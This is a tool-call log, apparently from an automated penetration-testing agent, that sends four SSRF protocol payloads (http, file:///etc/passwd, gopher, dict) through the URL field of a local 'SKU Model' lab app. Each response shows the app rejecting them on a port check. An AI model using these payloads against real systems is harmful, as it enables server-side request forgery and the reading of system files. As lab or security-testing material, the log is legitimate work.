# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: ssrf_protocol_payloads_batch
- **Call ID**: 3JWaL1oyO2L1C5KYx7z9q4QwqPk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A8081%2Findex.php
    file%3A%2F%2F%2Fetc%2Fpasswd
    gopher%3A%2F%2F127.0.0.1%3A8081%2F_GET
    dict%3A%2F%2F127.0.0.1%3A8081%2Finfo
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/4] dict%3A%2F%2F127.0.0.1%3A8081%2Finfo -> Status: 200, Size: 616 bytes
[info] [3/4] gopher%3A%2F%2F127.0.0.1%3A8081%2F_GET -> Status: 200, Size: 618 bytes
[info] [1/4] http%3A%2F%2F127.0.0.1%3A8081%2Findex.php -> Status: 200, Size: 621 bytes
[info] [2/4] file%3A%2F%2F%2Fetc%2Fpasswd -> Status: 200, Size: 608 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2137823458.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #4 ---
Path: dict%3A%2F%2F127.0.0.1%3A8081%2Finfo
Status: 200
Size: 616 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:53:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 616

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="dict://127.0.0.1:8081/info" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>


--- Request #3 ---
Path: gopher%3A%2F%2F127.0.0.1%3A8081%2F_GET
Status: 200
Size: 618 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:53:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 618

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="gopher://127.0.0.1:8081/_GET" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>


--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A8081%2Findex.php
Status: 200
Size: 621 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:53:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 621

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:8081/index.php" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>


--- Request #2 ---
Path: file%3A%2F%2F%2Fetc%2Fpasswd
Status: 200
Size: 608 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:53:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 608

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="file:///etc/passwd" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      dict%3A%2F%2F127.0.0.1%3A8081%2Finfo               200      616       
[info] 3      gopher%3A%2F%2F127.0.0.1%3A8081%2F_GET             200      618       
[info] 1      http%3A%2F%2F127.0.0.1%3A8081%2Findex.php          200      621       
[info] 2      file%3A%2F%2F%2Fetc%2Fpasswd                       200      608       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
